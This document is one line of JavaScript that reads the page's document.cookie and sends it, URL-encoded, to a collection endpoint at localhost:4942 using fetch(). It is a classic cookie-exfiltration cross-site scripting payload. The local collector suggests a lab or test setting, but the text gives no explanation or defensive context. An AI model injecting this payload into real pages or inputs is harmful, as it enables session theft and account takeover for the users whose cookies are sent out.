const value = document.cookie; fetch(`http://localhost:4942/api/collect?c=${encodeURIComponent(value)}`);
